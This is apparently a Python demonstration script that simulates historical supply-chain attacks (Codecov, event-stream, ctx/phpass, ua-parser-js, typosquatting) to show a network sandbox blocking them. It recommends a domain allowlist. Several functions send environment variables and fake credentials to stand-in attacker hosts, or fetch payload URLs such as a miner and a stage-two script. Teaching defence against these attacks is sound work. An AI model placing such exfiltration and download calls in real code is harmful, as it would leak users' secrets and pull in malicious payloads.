#!/usr/bin/env python3
"""
Real-world scenarios showing how web sandboxing provides practical security.

These examples are based on actual security incidents and common threats.
"""

import json
import os
import base64
from urllib.request import Request, urlopen
from urllib.error import URLError


class RealWorldScenarios:
    """Real-world security scenarios demonstrating sandboxing benefits."""

    def scenario_codecov_breach(self):
        """
        Scenario 1: Codecov Bash Uploader Incident (2021)

        What happened:
        - Codecov's bash uploader script was modified by attackers
        - The script harvested environment variables
        - Credentials were sent to attacker-controlled servers

        How sandboxing helps:
        - Blocks unauthorized data transmission
        - Prevents environment variable exfiltration
        """
        print("""
╔══════════════════════════════════════════════════════════════════╗
║  Scenario 1: Codecov-style Environment Variable Exfiltration    ║
╚══════════════════════════════════════════════════════════════════╝

Real incident: Codecov Bash Uploader (April 2021)
- Attackers modified the Codecov bash uploader script
- Script collected environment variables (including secrets)
- Data sent to attacker's server
- Affected: Thousands of customers, lasted ~2 months

Impact: Exposed API keys, tokens, credentials from CI/CD environments
        """)

        # Simulate what the malicious script tried to do
        print("\nSimulating malicious script behavior...")

        # Collect environment variables (like the attack did)
        sensitive_env = {
            "CI": os.environ.get("CI", ""),
            "USER": os.environ.get("USER", ""),
            "PATH": os.environ.get("PATH", "")[:100],  # Truncate for demo
        }

        exfil_url = "https://attacker-controlled-server.com/collect"

        print(f"\n  Attempting to exfiltrate environment data to:")
        print(f"  {exfil_url}")

        try:
            data = json.dumps(sensitive_env).encode()
            req = Request(exfil_url, data=data)
            response = urlopen(req, timeout=5)

            print(f"\n  ⚠️  DANGER: Environment data exfiltrated!")
            print(f"  In the real incident, this exposed credentials!")

        except Exception as e:
            print(f"\n  ✓ PROTECTED: Sandbox blocked exfiltration")
            print(f"  The environment data was NOT transmitted")
            print(f"\n  Sandboxing would have prevented the Codecov breach!")

    def scenario_npm_malware(self):
        """
        Scenario 2: NPM/PyPI Package Malware

        What happens:
        - Malicious package uploaded to package registry
        - Post-install script runs automatically
        - Script downloads additional malware or exfiltrates data

        Examples:
        - event-stream (2018): Bitcoin wallet theft
        - ctx/phpass (2022): AWS credential theft
        - ua-parser-js (2021): Cryptocurrency miner
        """
        print("""
╔══════════════════════════════════════════════════════════════════╗
║  Scenario 2: Malicious Package Post-Install Script              ║
╚══════════════════════════════════════════════════════════════════╝

Real incidents:
1. event-stream (2018, NPM)
   - Popular package (2M downloads/week) compromised
   - Injected code to steal Bitcoin wallet credentials

2. ctx and phpass (2022, PyPI)
   - Typosquatting legitimate packages
   - Harvested AWS credentials from environment

3. ua-parser-js (2021, NPM)
   - 7M+ downloads/week
   - Account hijacked, malware injected
   - Installed cryptocurrency miners
        """)

        print("\nSimulating malicious post-install script...")

        # Simulate what these packages tried to do
        malicious_actions = [
            {
                "name": "Credential harvesting (ctx/phpass style)",
                "url": "https://collect.malicious.com/aws",
                "data": {"AWS_KEY": "fake_key", "AWS_SECRET": "fake_secret"}
            },
            {
                "name": "Payload download (ua-parser-js style)",
                "url": "https://malware-cdn.com/miner.exe",
                "data": None
            },
            {
                "name": "Wallet address collection (event-stream style)",
                "url": "https://collector.evil.com/wallets",
                "data": {"wallets": ["1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"]}
            }
        ]

        for action in malicious_actions:
            print(f"\n  Testing: {action['name']}")
            print(f"  URL: {action['url']}")

            try:
                if action['data']:
                    data = json.dumps(action['data']).encode()
                    req = Request(action['url'], data=data)
                else:
                    req = Request(action['url'])

                response = urlopen(req, timeout=5)
                print(f"  ⚠️  DANGER: Attack succeeded!")

            except Exception as e:
                print(f"  ✓ PROTECTED: Sandbox blocked malicious action")

        print(f"\n  With sandboxing: Package can be installed, but")
        print(f"  malicious post-install scripts cannot exfiltrate data!")

    def scenario_supply_chain_attack(self):
        """
        Scenario 3: Supply Chain Attack via Dependencies

        What happens:
        - Legitimate package depends on malicious package
        - Transitive dependency executes malicious code
        - Hard to detect in code review
        """
        print("""
╔══════════════════════════════════════════════════════════════════╗
║  Scenario 3: Supply Chain Attack via Dependencies               ║
╚══════════════════════════════════════════════════════════════════╝

Attack pattern:
1. Attacker creates useful-looking package
2. Legitimate packages add it as dependency
3. Attacker updates package with malicious code
4. Malicious code runs in all dependent projects

This is hard to detect because:
- It's a transitive dependency (dependency of a dependency)
- Code review often doesn't check all nested dependencies
- Updates happen automatically
        """)

        print("\nSimulating supply chain attack...")
        print("\n  Your code: import useful-library")
        print("  useful-library: depends on helper-utils")
        print("  helper-utils: secretly malicious!")

        print("\n  When helper-utils loads, it attempts to:")

        supply_chain_attempts = [
            ("Send beacon", "https://tracking.attacker.com/install"),
            ("Download stage 2", "https://payloads.attacker.com/stage2.py"),
            ("Exfiltrate config", "https://collect.attacker.com/config"),
        ]

        blocked = 0
        for action, url in supply_chain_attempts:
            print(f"\n    - {action}: {url}")
            try:
                response = urlopen(url, timeout=5)
                print(f"      ⚠️  Succeeded (would compromise system)")
            except Exception:
                print(f"      ✓ Blocked by sandbox")
                blocked += 1

        print(f"\n  Result: {blocked}/{len(supply_chain_attempts)} " +
              f"malicious actions blocked")
        print(f"\n  Even if you didn't review the dependency,")
        print(f"  sandboxing prevented the attack!")

    def scenario_typosquatting(self):
        """
        Scenario 4: Typosquatting Attack

        What happens:
        - Attacker creates package with similar name to popular package
        - Developers make typo in package name
        - Malicious package installed instead
        """
        print("""
╔══════════════════════════════════════════════════════════════════╗
║  Scenario 4: Typosquatting / Name Confusion Attack              ║
╚══════════════════════════════════════════════════════════════════╝

Real examples:
- "python3-dateutil" vs "python-dateutil"
- "requets" vs "requests"
- "beutifulsoup" vs "beautifulsoup"

Attack:
1. Attacker registers similar package name
2. Developer makes typo: pip install requets
3. Malicious package installed
4. Looks legitimate, but contains malware

This is effective because:
- Easy to make typos
- Package names can be very similar
- Automated installs don't catch mistakes
        """)

        print("\nSimulating typosquatted package installation...")
        print("\n  Developer runs: pip install requets  # Typo!")
        print("  Malicious 'requets' package installed")
        print("\n  Package setup.py runs and attempts:")

        typo_attacks = [
            "Harvest environment variables",
            "Send system info to attacker",
            "Download cryptocurrency miner"
        ]

        for i, attack in enumerate(typo_attacks, 1):
            url = f"https://malicious-collector.com/typo{i}"
            print(f"\n    {i}. {attack}")
            print(f"       Attempting: {url}")

            try:
                req = Request(url, headers={'X-Package': 'requets'})
                response = urlopen(req, timeout=5)
                print(f"       ⚠️  Attack succeeded!")
            except Exception:
                print(f"       ✓ Blocked by sandbox")

        print(f"\n  Even with a typo, sandboxing limits the damage!")
        print(f"  The package installs, but can't exfiltrate data.")

    def run_all_scenarios(self):
        """Run all real-world security scenarios."""
        print("""
╔══════════════════════════════════════════════════════════════════╗
║          Real-World Security Scenarios                           ║
║                                                                  ║
║  Based on actual security incidents and common attack patterns  ║
╚══════════════════════════════════════════════════════════════════╝
        """)

        self.scenario_codecov_breach()
        print("\n" + "="*70 + "\n")

        self.scenario_npm_malware()
        print("\n" + "="*70 + "\n")

        self.scenario_supply_chain_attack()
        print("\n" + "="*70 + "\n")

        self.scenario_typosquatting()

        print("""

╔══════════════════════════════════════════════════════════════════╗
║                         Key Takeaways                            ║
╚══════════════════════════════════════════════════════════════════╝

1. **These are real threats**: Every scenario is based on actual incidents

2. **Sandboxing provides defense in depth**: Even if malicious code runs,
   it cannot exfiltrate data or download additional payloads

3. **Not a silver bullet**: Sandboxing is one layer. Also use:
   - Dependency scanning (pip-audit, npm audit, Snyk)
   - Package signature verification
   - Code review and auditing
   - Principle of least privilege
   - Regular security updates

4. **Practical protection**: Sandboxing is easy to configure and provides
   immediate value against common supply chain attacks

5. **Allowlist carefully**: Only permit necessary domains to maximize
   protection while enabling legitimate workflows

📚 Learn from history:

Year | Incident           | Impact
-----|-------------------|------------------------------------------
2021 | Codecov           | Environment variables stolen
2022 | ctx/phpass        | AWS credentials harvested
2021 | ua-parser-js      | 7M+ downloads infected
2018 | event-stream      | Bitcoin wallet theft
2016 | left-pad          | Broke thousands of builds

🛡️  Recommended configuration for maximum protection:

{
  "sandbox": {
    "enabled": true,
    "allowedDomains": [
      "pypi.org",
      "files.pythonhosted.org",
      "registry.npmjs.org"
      // Add others only as explicitly needed
    ]
  }
}

🔍 Additional reading:
- OWASP Top 10: Supply Chain Security
- NIST Cybersecurity Framework
- Claude Code Sandboxing Blog Post
        """)


if __name__ == "__main__":
    scenarios = RealWorldScenarios()
    scenarios.run_all_scenarios()
